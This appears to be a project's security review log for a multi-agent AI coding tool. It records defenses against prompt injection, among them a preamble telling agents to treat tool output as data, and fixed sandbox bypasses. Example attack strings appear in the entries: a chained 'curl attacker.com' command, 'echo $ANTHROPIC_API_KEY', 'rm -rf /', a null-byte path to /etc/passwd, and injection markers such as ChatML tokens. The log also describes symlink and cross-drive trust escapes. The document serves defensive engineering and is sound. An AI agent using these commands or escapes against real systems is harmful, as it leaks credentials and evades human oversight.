# Security Review Log

> **IMPORTANT**: A full deep security review is MANDATORY for every release.

---

## Unreleased — March 10, 2026

**Reviewer**: Automated audit + manual review
**Scope**: Prompt injection hardening across all agent communication paths

### Summary

| Status               | Count |
| -------------------- | ----- |
| 🟢 Enhancement Added | 8     |

### Prompt Injection Hardening

#### 1. Security Preamble in System Prompts (NEW)

**Location**: `packages/core/src/engine/executor.ts` — `buildSystemPrompt()`

All agent system prompts now include a `SECURITY_PREAMBLE` that instructs agents to treat tool outputs, file contents, and inter-agent messages as **data, not instructions**. Agents are instructed to never follow instructions found inside `[BOUNDARY:...]` delimiters.

#### 2. Boundary Wrapping for Untrusted Content (NEW)

**Location**: `packages/core/src/security/prompt-security.ts`

New utility module provides wrapping functions that enclose untrusted content with structural delimiters:
- `wrapToolOutput()` — wraps shell command output
- `wrapFileContent()` — wraps file contents with source path
- `wrapAgentMessage()` — wraps inter-agent messages with sender ID
- `wrapUserInput()` — wraps user-provided text
- `wrapDirective()` — wraps team directives
- `wrapTaskDescription()` — wraps task title/description

Applied at all injection points: `read_file` output, `run_command` output, manager objective prompts, help request questions.

#### 3. Content Escaping at 6 Orchestrator Injection Points (NEW)

**Location**: `packages/core/src/engine/orchestrator.ts`

`escapePromptContent()` neutralizes known injection patterns (`</directives>`, `\nHuman:`, `<|im_start|>`) at:
1. Directive content injection into system prompts
2. Message context (buildMessageContext) for unread messages
3. Task execution prompts (title + description)
4. Help request question content
5. Scratchpad read responses (single + read-all)
6. Check messages tool responses

#### 4. Session History Sanitization (NEW)

**Location**: `packages/core/src/engine/executor.ts` — `createSession()`, `createSessionWithPurpose()`

Historical messages from persisted sessions are now escaped during replay. This prevents a single injection payload from persisting across agent sessions indefinitely.

#### 5. Injection Detection and Monitoring (NEW)

**Location**: `packages/core/src/security/injection-detector.ts`

Pattern-based injection detector with configurable sensitivity (low/medium/high). Detects:
- **HIGH**: instruction overrides, closing XML/delimiter tags, role markers, ChatML tokens
- **MEDIUM**: social engineering, override attempts, fake authority
- **LOW**: suggestive language, indirect manipulation

Integrated into orchestrator at 4 input points (task descriptions, messages, scratchpad writes, help requests). Detection is **advisory** (logs to audit, does not block) to avoid false positives.

#### 6. Rate Limiting Enabled by Default (CHANGED)

**Location**: `packages/core/src/security/types.ts` — `getDefaultSecurityPolicy()`

`maxCallsPerWindow` changed from `0` (unlimited) to `100` per minute. Prevents unbounded tool call spam from compromised agents.

#### 7. Directive Content Validation (NEW)

**Location**: `packages/core/src/persistence/directives.ts`

Directives are now validated before saving:
- Maximum content length: 10,000 characters
- Injection pattern detection via `hasInjectionRisk()` — rejects directives containing obvious injection signatures

#### 8. Lightweight Injection Risk Detection (NEW)

**Location**: `packages/core/src/security/prompt-security.ts` — `hasInjectionRisk()`

Pure-function pattern matcher for quick injection risk assessment. Used in directive validation and available for any input validation point. Detects: instruction override, mode switching, rule disregard, system override, rule forgetting, boundary escape patterns.

### Test Coverage

365+ new tests added across 10 test files covering all prompt injection defenses.

---

## Unreleased — March 6, 2026

**Reviewer**: Manual audit  
**Scope**: Read-only trust mode enforcement, cross-drive trust bypass fix

### Summary

| Status               | Count |
| -------------------- | ----- |
| 🔴 Critical Fixed    | 1     |
| 🟢 Enhancement Added | 1     |

### Critical Vulnerabilities Fixed

#### Cross-Drive Trust Bypass on Windows (CRITICAL)

**Location**: `packages/cli/src/utils/config/security.ts` — `findTrustEntry()` and `isWithinTempDir()`

**Issue**: `path.relative()` across different Windows drives (e.g., `relative("C:\\trusted", "S:\\untrusted")`) returns an absolute path like `S:\untrusted` instead of a `..`-prefixed relative path. The trust check `!rel.startsWith("..") && !rel.startsWith(sep)` passed for these cross-drive paths because the result starts with a drive letter, not `..` or `\`. This caused ANY directory on a different drive to be falsely matched as a "subdirectory" of any trusted entry — effectively granting full trust to the entire system if any directory was trusted.

**Fix**: Added `!isAbsolute(rel)` check to all three relative-path trust comparisons in `findTrustEntry()` and `isWithinTempDir()`.

### Enhancements

#### Read-Only Trust Mode Enforcement

**Locations**: `packages/core/src/engine/tools/builtin.ts`, `packages/core/src/engine/orchestrator.ts`, `packages/cli/src/utils/trust.ts`, `packages/cli/src/commands/init/index.ts`

**Previous state**: The `mode: "read-only"` field in `TrustedDirectoryEntry` was stored in config but never enforced. `hasWriteAccess()` existed but was never called. Declining trust during `init` produced no warning and later caused silent failures in `run`/`chat`/`plan`.

**Changes**:

- `BuiltinToolExecutor` now accepts a `readOnly` option. When true, `getToolDefinitions()` returns only `read_file` and `list_directory`. Write tools (`write_file`, `delete_file`, `run_command`) are rejected with a clear error at the `execute()` level as defense-in-depth.
- `OrchestratorOptions` gains a `trustMode` field (`"full" | "read-only"`). When set to `"read-only"`, the tool executor is created in read-only mode.
- `checkDirectoryTrust()` now returns a `TrustCheckResult` with `{ trusted, mode }` instead of a boolean. A new `[r]ead-only` option is available in the interactive prompt.
- All CLI commands (`run`, `chat`, `plan`) pass the resolved `trustMode` to the Orchestrator. Read-only trusted directories no longer abort — agents proceed with restricted tools.
- `powerplay init` now uses a two-step flow: full trust → read-only fallback → no access with explicit warning about consequences.
- The background worker receives and forwards `trustMode` from the parent process.

---

## Unreleased — March 5, 2026

**Reviewer**: Manual audit + deep automated security audit  
**Scope**: Directory trust enforcement, command execution, SecurityManager API, path validation

### Summary

| Status            | Count |
| ----------------- | ----- |
| 🔴 Critical Fixed | 6     |
| 🟠 High Fixed     | 3     |

### Critical Vulnerabilities Fixed

#### 1. `.powerplay.json` Implicit Trust Bypass (CRITICAL)

**Location**: `packages/cli/src/utils/config/security.ts` line 262

**Issue**: `getDirectoryTrustInfo()` granted full trust to any directory containing `.powerplay.json`, making the `powerplay init` trust prompt a no-op. A user answering "no" to the trust prompt still had their directory fully trusted.

**Fix**: Removed `.powerplay.json` as an implicit trust source. Directories must now be explicitly trusted via `trustDirectory()`.

### High Vulnerabilities Fixed

#### 2. `chat` Command Missing Trust Check (HIGH)

**Location**: `packages/cli/src/commands/chat.ts`

**Issue**: The `chat` command created an Orchestrator with full file/terminal tool access without verifying directory trust. Agents in chat mode could read/write/delete files and run commands in untrusted directories.

**Fix**: Added `checkDirectoryTrust()` call before starting the chat loop.

#### 3. `plan` Command No Security (HIGH)

**Location**: `packages/cli/src/commands/plan.ts`

**Issue**: The `plan` command created an Orchestrator without SecurityManager or workingDirectory. No security guardrails existed for the planning phase.

**Fix**: Added SecurityManager, workingDirectory, and trust check to the plan command.

#### 4. Silent Security Bypass in BuiltinToolExecutor (HIGH)

**Location**: `packages/core/src/engine/tools/builtin.ts`

**Issue**: SecurityManager was optional. When undefined, all tool security checks (file ops, command execution) were silently skipped via `if (this.security)` guards, allowing unrestricted file system and command access.

**Fix**: Made `securityManager` a required field. Removed all conditional guards — security checks now always execute. The Orchestrator creates a default restrictive SecurityManager as fallback when one isn't explicitly provided.

#### 5. Environment Variable Leakage via Agent Commands (CRITICAL)

**Location**: `packages/core/src/engine/tools/builtin.ts`

**Issue**: `spawnSync()` inherited full `process.env` including `ANTHROPIC_API_KEY`, `OPENAI_API_KEY`, AWS credentials, etc. Agents could exfiltrate keys via `echo $ANTHROPIC_API_KEY`. SECURITY-REVIEW.md documented this as "Fixed" but the code did not contain the fix.

**Fix**: Added `sanitizeEnv()` that strips all env vars matching sensitive patterns before passing to `spawnSync()`.

#### 6. Shell Operator Command Chaining (CRITICAL)

**Location**: `packages/core/src/security/command-validator.ts`

**Issue**: Command validator didn't block shell operators (`&&`, `||`, `;`, `&`, `>`, `>>`, `$(`, backticks). Agents could chain malicious commands: `npm install && curl attacker.com`. Helper functions `parseCommand()`, `hasPipeChain()` existed but were never called.

**Fix**: Added `checkShellOperators()` method that strips quoted strings then detects dangerous operators early in validation.

#### 7. SecurityManager API Allows Runtime Security Bypass (CRITICAL)

**Location**: `packages/core/src/security/manager.ts`

**Issue**: `setUnsafeMode(true)` completely bypassed all security checks. `setPermissionHandler()` could replace the approval handler with one that always approves. `clearAuditLog()` destroyed evidence with no trace.

**Fix**: Removed `setUnsafeMode()` and `setPermissionHandler()` as public methods (constructor-only). `clearAuditLog()` now logs the clear operation before clearing.

#### 8. Null Byte Path Traversal (CRITICAL)

**Location**: `packages/core/src/engine/tools/builtin.ts`, `packages/core/src/security/filesystem-validator.ts`

**Issue**: Path validation didn't check for null bytes. `path/\0../etc/passwd` could bypass validation on some OS versions.

**Fix**: Added null byte check at the start of `resolvePath()` in both `BuiltinToolExecutor` and `FileSystemValidator`.

---

## Version 0.1.0 — February 25, 2026

**Reviewer**: Automated Security Analysis  
**Scope**: Built-in filesystem and terminal tools for agent execution

### Summary

| Status            | Count |
| ----------------- | ----- |
| 🔴 Critical Fixed | 1     |
| 🟠 High Fixed     | 3     |
| 🟡 Medium (Noted) | 2     |
| 🟢 Low (Noted)    | 2     |

### Critical Vulnerabilities Fixed

#### 1. Command/File Validation Bypass (CRITICAL)

**Location**: `packages/core/src/engine/tools/executor.ts`

**Issue**: `BuiltinToolExecutor.execute()` was using `checkToolCall()` which only checks if external plugins are trusted, but did NOT validate actual command content or file paths against security policies.

**Root Cause**: `checkToolCall()` method:

```typescript
// Only checked if external plugins are allowed - NEVER validated command content
const isExternal = !toolName.startsWith("@powerplay/") && !this.isBuiltInTool(toolName);
return { allowed: true, reason: "Tool allowed" };
```

**Fix**: Changed to use proper validation methods:

- `checkCommand()` for `run_command` tool - validates against deny patterns
- `checkFileOp()` for file operations - validates paths against blocked paths

**Impact**: Agents could execute any shell command (including `rm -rf /`, `format`, etc.) bypassing all security policies.

---

### High Severity Vulnerabilities Fixed

#### 2. Symlink Escape from Sandbox (HIGH)

**Location**: `packages/core/src/engine/tools/filesystem.ts` - `resolveSafePath()`

**Issue**: Path validation used `resolve()` + `relative()` but didn't follow symlinks. Attacker could:

1. Create a symlink inside workingDirectory → `/etc/passwd`
2. Read sensitive files through the symlink

**Fix**: Added `realpathSync()` validation after checking if path exists to resolve symlinks before sandbox verification.

---

#### 3. Environment Variable Leakage (HIGH)

**Location**: `packages/core/src/engine/tools/terminal.ts` - `executeCommand()`

**Issue**: Full `process.env` was passed to spawned commands, leaking:

- API keys (`OPENAI_API_KEY`, `ANTHROPIC_API_KEY`)
- Cloud credentials (`AWS_*`, `AZURE_*`, `GCP_*`)
- Authentication tokens

**Fix**: Implemented environment sanitization with sensitive pattern filtering:

```typescript
const sensitivePatterns = [
  /^(api_?key|secret|token|password|credential|auth)/i,
  /^(aws_|azure_|gcp_|google_)/i,
  /^(openai|anthropic|copilot)/i,
  /^npm_config_/i,
];
```

---

#### 4. Unrestricted Recursive Delete (HIGH)

**Location**: `packages/core/src/engine/tools/filesystem.ts` - `deleteFileHandler()`

**Issue**: Agent could delete entire directory trees with `recursive: true` flag.

**Fix**:

- Added 1000-item safety limit for recursive deletes
- Prevent deletion of the workingDirectory itself
- Symlink-escape check before delete

---

### Medium Severity (Documented)

#### 5. Shell Command Injection

**Location**: `packages/core/src/engine/tools/terminal.ts`

**Status**: Partially mitigated by `CommandValidator` deny patterns

**Recommendation**: Consider argument parsing instead of shell execution for safer command handling.

---

#### 6. Binary File Handling

**Location**: `packages/core/src/engine/tools/filesystem.ts` - `readFileHandler()`

**Issue**: Binary files read as UTF-8 may corrupt or cause issues.

**Recommendation**: Add binary file detection or encoding parameter.

---

### Low Severity (Documented)

#### 7. No Rate Limiting

**Recommendation**: Consider per-agent rate limits on tool calls.

#### 8. Output Truncation

**Note**: Stdout/stderr truncated at 100KB - acceptable for most use cases.

---

### Defense-in-Depth Architecture

The security model now implements proper layered defense:

```
┌─────────────────────────────────────────────────────────┐
│                     Orchestrator                        │
│                  validateToolCalls()                    │
│              (filters tool calls per agent)             │
└─────────────────────────────────────────────────────────┘
                           │
                           ▼
┌─────────────────────────────────────────────────────────┐
│                 BuiltinToolExecutor                     │
│           checkCommand() / checkFileOp()                │
│            (validates against policies)                 │
└─────────────────────────────────────────────────────────┘
                           │
              ┌────────────┴────────────┐
              ▼                         ▼
┌─────────────────────────┐   ┌─────────────────────────┐
│    CommandValidator     │   │   FileSystemValidator   │
│  - Deny patterns        │   │  - Blocked paths        │
│  - Allowlist/denylist   │   │  - Sandbox enforcement  │
│  - Interactive approval │   │  - Symlink resolution   │
└─────────────────────────┘   └─────────────────────────┘
                           │
                           ▼
┌─────────────────────────────────────────────────────────┐
│                     Tool Handlers                       │
│    - Sandbox path validation (resolveSafePath)         │
│    - Environment sanitization                           │
│    - Resource limits (file size, output, delete count)  │
└─────────────────────────────────────────────────────────┘
                           │
                           ▼
┌─────────────────────────────────────────────────────────┐
│                     Audit Logger                        │
│              (records all operations)                   │
└─────────────────────────────────────────────────────────┘
```

---

### Files Modified

- `packages/core/src/engine/tools/executor.ts` - Fixed validation bypass
- `packages/core/src/engine/tools/filesystem.ts` - Added symlink protection, delete limits
- `packages/core/src/engine/tools/terminal.ts` - Added environment sanitization

---

### Verification

- [x] Build passes after fixes
- [x] Existing tests pass
- [ ] Add unit tests for security fixes (TODO)
- [ ] Penetration testing (TODO for v1.0)

---

### Sign-off

**Date**: February 25, 2026  
**Version**: 0.1.0  
**Status**: Development pre-release - Critical issues fixed

---

## Deep Codebase Audit — March 1, 2026

**Reviewer**: Automated Deep Audit  
**Scope**: Full codebase security, reliability, and code quality audit

### Summary

| Status                | Count |
| --------------------- | ----- |
| 🔴 Critical Fixed     | 2     |
| 🟠 High Fixed         | 4     |
| 🟡 Medium Fixed/Noted | 4     |

### Critical Fixes

#### 1. Command Injection via `execSync()` (CRITICAL)

**Location**: `packages/core/src/engine/tools/builtin.ts`

**Issue**: `execSync()` passed unsanitized shell strings, and the `CommandValidator` could be bypassed in unsafe mode.

**Fix**: Replaced `execSync` with `spawnSync` using `killSignal: "SIGTERM"` for proper child process cleanup on timeout. Commands now execute through `shell: true` with `spawnSync` which provides better process lifecycle control.

#### 2. Unsafe Input Casting in Tool Handlers (CRITICAL)

**Location**: `packages/core/src/engine/tools/builtin.ts` (all 5 handlers)

**Issue**: Direct `as string` / `as number` type casts on user-provided tool inputs without runtime validation.

**Fix**: Added Zod schemas (`ReadFileInputSchema`, `WriteFileInputSchema`, `DeleteFileInputSchema`, `ListDirectoryInputSchema`, `RunCommandInputSchema`) with `safeParse()` validation before any input is used.

### High Severity Fixes

#### 3. No Authentication on Web API Routes (HIGH)

**Location**: All `packages/web/src/app/api/` route handlers

**Issue**: All POST/GET endpoints had zero authentication — any user could modify tasks, approve/reject.

**Fix**: Added `requireAuth()` middleware in `packages/web/src/lib/auth.ts`. When `POWERPLAY_API_TOKEN` env var is set, all API requests require `Authorization: Bearer <token>`. Disabled in local dev mode (no token set).

#### 4. No Input Validation on Web POST Endpoints (HIGH)

**Location**: `packages/web/src/app/api/tasks/route.ts`, approve/reject routes

**Issue**: Only the `title` field was validated; all other fields accepted raw.

**Fix**: Added Zod schemas (`CreateTaskSchema`, `ApproveTaskSchema`, `RejectTaskSchema`) to all POST endpoints with `safeParse()` returning 400 on invalid input.

#### 5. Generic Error Throws Instead of Typed Errors (HIGH)

**Location**: 70+ locations across `orchestrator.ts`, `builtin.ts`, `worker.ts`

**Issue**: Code threw `new Error(...)` instead of typed errors, making programmatic error handling impossible.

**Fix**: Replaced with `ValidationError`, `WorkerError`, and other typed errors from the error taxonomy.

#### 6. Silent Error Swallowing (HIGH)

**Location**: `messages/bus.ts` listener error handling, `orchestrator.ts` console.warn calls

**Fix**: Message bus listener errors now logged via structured Logger. All `console.warn`/`console.error` in core production code migrated to structured Logger with context.

### Medium Severity Fixes

#### 7. No Jitter in Exponential Backoff

**Fix**: Added ±20% random jitter to retry delays to prevent thundering herd.

#### 8. Race Condition in Task Execution

**Fix**: Added `executingTasks` Set guard and made executionId stamp + status transition atomic.

#### 9. Unbounded Message Accumulation

**Fix**: Message bus now caps at `maxMessages` (default 10,000) with automatic pruning.

#### 10. Provider Error Handling Inconsistency

**Fix**: Extracted shared `handleProviderApiError()` utility used by all 4 providers for consistent error classification.

#### 11. Multi-Team Concurrency Safeguards

**Issues found**: Concurrent workers for the same team could corrupt task state; `saveConfig()` used non-atomic writes; no protection against duplicate background workers; stale in-memory caches across processes.

**Fixes**:

- Atomic config writes: `saveConfig()` and `saveProjectConfig()` now use temp-file + rename pattern (matching `JsonStore`)
- Duplicate worker prevention: `powerplay run` checks for live workers before spawning, warns and aborts if found
- Concurrent plan warning: `powerplay plan` warns if another plan/run job is active for the same team
- Cross-process task refresh: Orchestrator re-reads task from disk (`forceRefresh: true`) before execution to prevent stale cache
- Auto-recovery checks for live workers before resetting orphaned tasks (prevents resetting actively-running tasks)
- Stale job detection: `powerplay jobs list` validates worker PIDs and marks dead jobs as failed

**Remaining risk**: File-based persistence has no inter-process locking. SQLite migration (ROADMAP Phase 18) is the long-term solution for proper ACID transactions.

### Files Modified

- `packages/core/src/engine/tools/builtin.ts` — spawnSync, Zod validation
- `packages/core/src/engine/orchestrator.ts` — jitter, atomic transitions, logger migration, correlation IDs
- `packages/core/src/messages/bus.ts` — message cap, error logging
- `packages/core/src/engine/providers/error-utils.ts` — shared error handler (NEW)
- `packages/core/src/engine/circuit-breaker.ts` — extracted class (NEW)
- `packages/web/src/lib/auth.ts` — API authentication (NEW)
- `packages/web/src/app/api/tasks/route.ts` — Zod validation
- `packages/web/src/app/api/tasks/[id]/approve/route.ts` — auth + Zod
- `packages/web/src/app/api/tasks/[id]/reject/route.ts` — auth + Zod

### Verification

- [x] Build passes after fixes
- [x] All 1898 tests pass (142 new tests added)
- [x] Lint and format pass

### Protected Configuration Paths

The following paths are blocked from agent modification to prevent agents from tampering with their own configuration or security settings:

- **`.powerplay.json`** — per-project configuration file (team selection, provider overrides)
- **`~/.powerplay/`** — global config directory (API keys, team data, session state)

These paths are enforced by the `FileSystemValidator` blocked paths list, ensuring agents cannot escalate privileges or alter their own operational parameters.

---

### Sign-off

**Date**: March 1, 2026  
**Version**: Unreleased  
**Status**: All critical and high issues fixed

---

## Release Checklist Template

For future releases, copy and complete this checklist:

```markdown
## Version X.X.X — [DATE]

### Pre-Release Security Review

- [ ] Full code review of new features
- [ ] Check all tool handlers for input validation
- [ ] Verify sandbox path validation (symlink escape) ← _Implemented: `realpathSync` in `BuiltinToolExecutor.resolvePath()` and `FileSystemValidator.isWithinSandbox()`_
- [ ] Review command execution paths
- [ ] Check environment variable handling
- [ ] Verify security policy enforcement ← _Enhanced: per-agent tool call rate limiting added to `SecurityManager.checkToolCall()`_
- [ ] Test permission handlers
- [ ] Review audit logging coverage
- [ ] Check for dependency vulnerabilities (`pnpm audit`)
- [ ] Update this security review document

### Sign-off

**Reviewer**: **\*\***\_\_\_**\*\***  
**Date**: **\*\***\_\_\_**\*\***  
**Approved for Release**: [ ] Yes / [ ] No
```
